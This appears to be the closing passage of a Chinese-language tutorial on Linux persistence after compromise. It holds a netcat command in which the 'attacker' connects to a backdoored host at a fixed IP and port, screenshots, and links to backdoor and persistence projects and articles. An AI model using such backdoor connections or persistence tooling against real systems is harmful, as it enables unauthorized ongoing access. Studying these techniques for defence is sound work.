![1703556528066-3c0978b5-2346-4d04-9fc8-ddf2e4a7dafb.png](image_Linux权限维持/1703556528066-3c0978b5-2346-4d04-9fc8-ddf2e4a7dafb-513065.png)
攻击者远程连接被控端
```c
nc 10.3.4.99 3177
```
![1703556567637-a5f19658-a299-4629-8025-37ba6a0efd92.png](image_Linux权限维持/1703556567637-a5f19658-a299-4629-8025-37ba6a0efd92-087673.png)

# 关联项目
[tsh](https://github.com/orangetw/tsh)
[backdoors](https://github.com/iamckn/backdoors) 
[Pkeep](https://github.com/S-ixpence/Pkeep)
[DynastyPersist](https://github.com/Trevohack/DynastyPersist)
# 参考文章
1. [Linux权限维持总结](https://www.cnblogs.com/-mo-/p/12337766.html)
2. [Linux下常见的权限维持方式](https://cloud.tencent.com/developer/article/1597797)
3. [Linux权限维持](https://xz.aliyun.com/t/7338#toc-29)
4. [Linux 下的权限维持](https://www.v4ler1an.com/2020/12/backdoor/#2-%E5%A2%9E%E5%8A%A0%E8%B6%85%E7%BA%A7%E7%94%A8%E6%88%B7)
